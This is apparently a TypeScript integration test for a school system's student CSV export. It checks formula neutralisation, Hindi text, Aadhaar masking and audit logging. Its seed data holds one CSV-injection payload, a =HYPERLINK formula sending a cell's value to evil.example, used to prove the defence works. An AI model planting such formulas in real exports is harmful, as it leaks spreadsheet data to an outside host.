/** P1-10 through the real route: safe CSV, masked Aadhaar, and an audit row. */
import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import supertest from 'supertest';
import type { FastifyInstance } from 'fastify';
import { buildApp } from '../../src/index';
import { prisma } from '../../src/config/database';
import { createTestInstitution, createTestUser, createTestSession, createTestClass, createTestSection, cleanupTestData } from '../setup';

describe('student CSV export', () => {
    let app: FastifyInstance;
    let request: ReturnType<typeof supertest>;
    let institutionId: string;
    let cookie: string;

    beforeAll(async () => {
        app = await buildApp();
        await app.ready();
        request = supertest(app.server);
        institutionId = (await createTestInstitution()).id;
        const admin = await createTestUser(institutionId, 'school_admin');
        cookie = (await createTestSession(admin.id)).cookie;
        const sectionId = (await createTestSection((await createTestClass(institutionId)).id)).id;
        await prisma.student.create({
            data: {
                institutionId, sectionId, admissionNumber: 'EXP-1', name: '=HYPERLINK("http://evil.example/?x="&A1,"Click")',
                sex: 'female', dob: new Date('2012-02-02'), status: 'active', customData: {}, aadharNumber: '234567890123',
            },
        });
        await prisma.student.create({
            data: { institutionId, sectionId, admissionNumber: 'EXP-2', name: 'आरव शर्मा', sex: 'male', dob: new Date('2012-03-03'), status: 'active', customData: {} },
        });
    });

    afterAll(async () => {
        await prisma.auditLog.deleteMany({ where: { institutionId } });
        await cleanupTestData(institutionId);
        await app.close();
    });

    it('ships neutralised formulas, intact Hindi, masked Aadhaar, and logs the export', async () => {
        const res = await request.get('/api/v1/student/export?columns=admissionNumber,name,aadharNumber')
            .set('Cookie', cookie).set('x-institution-id', institutionId)
            .buffer(true).parse((r, cb) => { const parts: Buffer[] = []; r.on('data', (d: Buffer) => parts.push(d)); r.on('end', () => cb(null, Buffer.concat(parts))); });
        expect(res.status).toBe(200);
        expect(res.headers['content-type']).toContain('charset=utf-8');
        const text = (res.body as Buffer).toString('utf8');
        expect(text.charCodeAt(0)).toBe(0xfeff);
        expect(text).toContain(`"'=HYPERLINK(`);
        expect(text).toContain('"आरव शर्मा"');
        expect(text).toContain('XXXX XXXX 0123');
        expect(text).not.toContain('234567890123');

        await new Promise((r) => setTimeout(r, 200)); // logAudit is fire-and-forget
        const audit = await prisma.auditLog.findMany({ where: { institutionId, action: 'student.export' } });
        expect(audit).toHaveLength(1);
        expect(audit[0].changes).toMatchObject({ columns: ['admissionNumber', 'name', 'aadharNumber'], rows: 2 });
    });
});
